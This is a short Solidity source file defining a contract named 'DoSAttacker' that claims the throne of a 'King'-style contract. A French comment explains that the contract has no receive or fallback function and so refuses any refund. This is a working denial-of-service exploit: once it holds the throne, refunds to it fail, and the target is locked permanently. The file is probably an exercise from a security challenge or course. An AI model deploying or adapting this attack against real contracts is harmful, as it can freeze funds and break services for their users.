// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IThrone {
    function claimThrone() external payable;
}

// Ce contrat n'a ni receive ni fallback : il refuse tout remboursement.
contract DoSAttacker {
    function attack(address target) external payable {
        IThrone(target).claimThrone{value: msg.value}();
    }
}
